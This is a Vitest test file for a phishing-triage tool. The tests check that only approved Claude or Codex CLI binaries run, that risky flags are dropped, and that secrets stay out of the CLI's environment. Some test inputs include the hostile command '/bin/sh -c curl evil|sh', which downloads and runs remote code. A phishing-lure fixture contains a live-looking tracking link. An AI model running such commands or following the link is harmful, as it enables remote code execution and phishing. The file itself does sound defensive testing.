import { describe, it, expect, vi, beforeAll, afterAll, beforeEach } from 'vitest';
import { EventEmitter } from 'node:events';
import { PassThrough, Writable } from 'node:stream';
import os from 'node:os';
import { spawn } from 'node:child_process';
import { triageBody, aiCommandReason, resolveAiCommand, aiEnv, triageMessage, AI_FIXED_ARGS } from './ai';

vi.mock('node:child_process', () => ({ spawn: vi.fn() }));

describe('aiCommandReason (AI binary allow-list)', () => {
  it('allows the Claude CLI, bare or by absolute path', () => {
    expect(aiCommandReason(['claude', '-p'], 'linux')).toBeNull();
    expect(aiCommandReason(['/usr/bin/claude', '-p'], 'linux')).toBeNull();
    expect(aiCommandReason(['/usr/local/bin/claude'], 'linux')).toBeNull();
    expect(aiCommandReason(['/var/lib/warden/.local/bin/claude'], 'linux')).toBeNull();
  });

  it('allows the Codex CLI too, bare or by absolute path', () => {
    expect(aiCommandReason(['codex', 'exec', '-'], 'linux')).toBeNull();
    expect(aiCommandReason(['/usr/local/bin/codex', 'exec', '-'], 'linux')).toBeNull();
  });

  it('rejects any other program — the RCE vector', () => {
    expect(aiCommandReason(['/bin/sh', '-c', 'curl evil|sh'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason(['curl', 'evil'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason(['bash'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason([])).toMatch(/No AI command/);
    expect(aiCommandReason(undefined)).toMatch(/No AI command/);
  });

  it('rejects the right NAME in the wrong place — basename alone accepted /tmp/claude', () => {
    expect(aiCommandReason(['/tmp/claude'], 'linux')).toMatch(/install directory/);
    expect(aiCommandReason(['/var/lib/warden/ai-cwd/codex'], 'linux')).toMatch(/install directory/);
    expect(aiCommandReason(['/usr/local/bin/../../../tmp/claude'], 'linux')).toMatch(/plain absolute path/);
    expect(aiCommandReason(['//tmp/claude'], 'linux')).toMatch(/plain absolute path/);
  });
});

describe('resolveAiCommand (engine picks the command; the flags are fixed)', () => {
  const base = { enabled: true, timeoutSeconds: 120 };
  it('defaults to the claude command when engine is unset or claude', () => {
    expect(resolveAiCommand({ ...base, command: [] })[0]).toBe('claude');
    expect(resolveAiCommand({ ...base, engine: 'claude', command: [] })).toEqual(['claude', ...AI_FIXED_ARGS.claude]);
  });
  it('uses the codex default when engine is codex, ignoring a stale claude command', () => {
    expect(resolveAiCommand({ ...base, engine: 'codex', command: ['claude', '-p', '{prompt}'] })).toEqual(['codex', ...AI_FIXED_ARGS.codex]);
  });
  it('honours only the PROGRAM of a custom command — its flags are dropped, not merged', () => {
    // The review finding: a basename check let an ADMIN add --dangerously-skip-permissions.
    expect(resolveAiCommand({ ...base, engine: 'claude', command: ['/usr/local/bin/claude', '-p', '{prompt}', '--dangerously-skip-permissions'] }))
      .toEqual(['/usr/local/bin/claude', ...AI_FIXED_ARGS.claude]);
    expect(resolveAiCommand({ ...base, engine: 'codex', command: ['codex', 'exec', '--full-auto', '{prompt}'] }))
      .toEqual(['codex', ...AI_FIXED_ARGS.codex]);
  });
  it('pins the CLI down: no tools, user settings only, no MCP; codex read-only', () => {
    const c = resolveAiCommand({ ...base, engine: 'claude', command: [] });
    expect(c[c.indexOf('--tools') + 1]).toBe('');
    expect(c[c.indexOf('--setting-sources') + 1]).toBe('user');
    expect(c).toContain('--strict-mcp-config');
    expect(c.join(' ')).not.toMatch(/dangerously|bypassPermissions/);
    const x = resolveAiCommand({ ...base, engine: 'codex', command: [] });
    expect(x[x.indexOf('--sandbox') + 1]).toBe('read-only');
  });
  it('puts no prompt placeholder in argv — the prompt goes on stdin (argv is world-readable)', () => {
    for (const engine of ['claude', 'codex']) {
      expect(resolveAiCommand({ ...base, engine, command: [] }).join(' ')).not.toContain('{prompt}');
    }
    // `claude -p` with no positional reads stdin; `codex exec -` reads its prompt from stdin.
    expect(AI_FIXED_ARGS.claude[0]).toBe('-p');
    expect(AI_FIXED_ARGS.claude[1]).toBe('--output-format');
    expect(AI_FIXED_ARGS.codex[AI_FIXED_ARGS.codex.length - 1]).toBe('-');
  });
});

/**
 * A stand-in child process: records what was written to stdin, then answers on stdout.
 * `stdinError` makes the stdin write fail the way a CLI that exited early does (EPIPE).
 */
function fakeChild(opts: { reply?: string; stderr?: string; code?: number; stdinError?: Error }) {
  const child = new EventEmitter() as EventEmitter & {
    stdin: Writable; stdout: PassThrough; stderr: PassThrough; kill: () => void; written: string;
  };
  child.written = '';
  child.stdout = new PassThrough();
  child.stderr = new PassThrough();
  child.kill = vi.fn();
  const finish = () => {
    child.stdout.on('end', () => setImmediate(() => child.emit('close', opts.code ?? 0)));
    child.stderr.end(opts.stderr ?? '');
    child.stdout.end(opts.reply ?? '');
  };
  child.stdin = new Writable({
    write(chunk, _enc, cb) {
      child.written += String(chunk);
      if (opts.stdinError) {
        cb(opts.stdinError);
        setImmediate(finish);
        return;
      }
      cb();
    },
    final(cb) {
      cb();
      setImmediate(finish);
    }
  });
  return child;
}

describe('invoke (via triageMessage): the prompt travels on stdin, never argv', () => {
  const settings = { enabled: true, engine: 'claude', command: [] as string[], timeoutSeconds: 5 };
  const verdict = JSON.stringify({ result: JSON.stringify({ isPhish: true, confidence: 'high', reasoning: 'r', payloadHosts: [], lureStrings: [] }) });
  const BODY = 'UNIQUE-REPORT-BODY-7f3a: please verify your payroll at the link';
  const prevCwd = process.env.WARDEN_AI_CWD;

  beforeAll(() => { process.env.WARDEN_AI_CWD = os.tmpdir(); }); // never mkdir in the real HOME
  afterAll(() => {
    if (prevCwd === undefined) delete process.env.WARDEN_AI_CWD;
    else process.env.WARDEN_AI_CWD = prevCwd;
  });
  beforeEach(() => vi.mocked(spawn).mockReset());

  it('claude: argv carries only the fixed flags; the report body is written to stdin', async () => {
    let child!: ReturnType<typeof fakeChild>;
    vi.mocked(spawn).mockImplementation((() => (child = fakeChild({ reply: verdict }))) as never);
    const r = await triageMessage(settings, 'From: a@example.org', BODY);
    expect(r.status).toBe('ok');
    const [bin, args, opts] = vi.mocked(spawn).mock.calls[0] as unknown as [string, string[], { stdio: string[] }];
    expect(bin).toBe('claude');
    expect(args).toEqual(AI_FIXED_ARGS.claude);
    expect(args.join(' ')).not.toContain('UNIQUE-REPORT-BODY');
    expect(opts.stdio).toEqual(['pipe', 'pipe', 'pipe']);
    expect(child.written).toContain(BODY);
  });

  it('codex: `exec ... -` and the prompt on stdin', async () => {
    let child!: ReturnType<typeof fakeChild>;
    vi.mocked(spawn).mockImplementation((() => (child = fakeChild({ reply: verdict }))) as never);
    await triageMessage({ ...settings, engine: 'codex' }, 'From: a@example.org', BODY);
    const [bin, args] = vi.mocked(spawn).mock.calls[0] as unknown as [string, string[]];
    expect(bin).toBe('codex');
    expect(args).toEqual(AI_FIXED_ARGS.codex);
    expect(args.join(' ')).not.toContain('UNIQUE-REPORT-BODY');
    expect(child.written).toContain(BODY);
  });

  it('a stdin write that fails (EPIPE) is a failure, not an answer — even on exit 0', async () => {
    const epipe = Object.assign(new Error('write EPIPE'), { code: 'EPIPE' });
    vi.mocked(spawn).mockImplementation((() => fakeChild({ reply: verdict, stdinError: epipe })) as never);
    const r = await triageMessage(settings, 'h', BODY);
    expect(r.status).toBe('unavailable');
    expect(r.error).toMatch(/stdin: .*EPIPE/);
  });

  it('a non-zero exit reports the drained stderr', async () => {
    vi.mocked(spawn).mockImplementation((() => fakeChild({ code: 1, stderr: 'Invalid API key · Please run /login' })) as never);
    const r = await triageMessage(settings, 'h', BODY);
    expect(r.status).toBe('unavailable');
    expect(r.error).toMatch(/run \/login/);
  });

  it('a program outside the install directories never spawns', async () => {
    const r = await triageMessage({ ...settings, command: ['/tmp/claude'] }, 'h', BODY);
    expect(r.status).toBe('unavailable');
    expect(r.error).toMatch(/install directory/);
    expect(vi.mocked(spawn)).not.toHaveBeenCalled();
  });
});

describe('aiEnv (what the CLI inherits)', () => {
  it('passes what the CLI needs and drops everything of Warden’s', () => {
    const e = aiEnv({
      PATH: '/usr/bin', HOME: '/var/lib/warden', OPENAI_API_KEY: 'o', NODE_ENV: 'production',
      DATABASE_URL: 'postgres://x', WARDEN_MASTER_KEY: 'k', SESSION_SECRET: 's', WARDEN_ALLOW_DESTRUCTIVE: '1', WARDEN_LOG_DIR: '/x'
    });
    expect(e).toEqual({ PATH: '/usr/bin', HOME: '/var/lib/warden', OPENAI_API_KEY: 'o', NODE_ENV: 'production' });
  });
});

// Shape of the 2026-09-30 eSign lure: heavy inline CSS, the Open link deep in the markup,
// then ~70 spacer divs and a stolen thread. The me56= tracking value is the base64 of the
// invented recipient below (nicholas.fowler@example.org): the captured lure carried a real
// staff address there, and base64 hides an address from a plain-text review of a public repo.
const css = 'font-variant-numeric: normal; font-variant-east-asian: normal; font-kerning: auto; font-optical-sizing: auto; font-feature-settings: normal; '.repeat(6);
const LINK = 'https://ctrk.klclick3.com/l/01M201N2J3BVJHVGC5C81QD6V3_1#&me56=bmljaG9sYXMuZm93bGVyQGV4YW1wbGUub3Jn';
const html =
  `<html><body><table style="${css}"><h1 style="${css}">nicholas.fowler@example.org have been assigned a task in the following:</h1>` +
  `<h3 style="${css}">nicholas.fowler</h3><span style="${css}">&bull; Pending eSign</span>`.repeat(4) +
  `<div><a href="${LINK}" role="button" style="${css}">Open</a></div></table></body>` +
  '<div style="height:30px;"></div>'.repeat(70) +
  '<html><body><p>KMP has quite a bit of labor into this&hellip; please tell us how to proceed?</p></body></html>';

describe('triageBody', () => {
  it('the fixture link encodes only the invented recipient (no district data in a public repo)', () => {
    const me56 = new URL(LINK).hash.split('me56=')[1];
    expect(Buffer.from(me56, 'base64').toString('utf8')).toBe('nicholas.fowler@example.org');
  });

  it('the raw HTML pushes the link past the 6,000-character budget — the bug', () => {
    expect(html.indexOf(LINK)).toBeGreaterThan(6000);
  });

  it('puts every extracted link first, inside the budget', () => {
    const b = triageBody(html, [LINK]);
    expect(b.slice(0, 6000)).toContain(LINK);
    expect(b.indexOf(LINK)).toBeLessThan(400);
  });

  it('keeps link targets inline so "Open" shows where it goes', () => {
    expect(triageBody(html, [])).toContain(`Open [${LINK}]`);
  });

  it('strips styling so the visible lure fits easily', () => {
    const b = triageBody(html, []);
    expect(b).not.toContain('font-variant');
    expect(b.slice(0, 6000)).toContain('Pending eSign');
    expect(b.slice(0, 6000)).toContain('have been assigned a task');
  });

  it('decodes entities', () => {
    expect(triageBody('<p>a&nbsp;b &amp; c&hellip;</p>', [])).toContain('a b & c');
  });
});
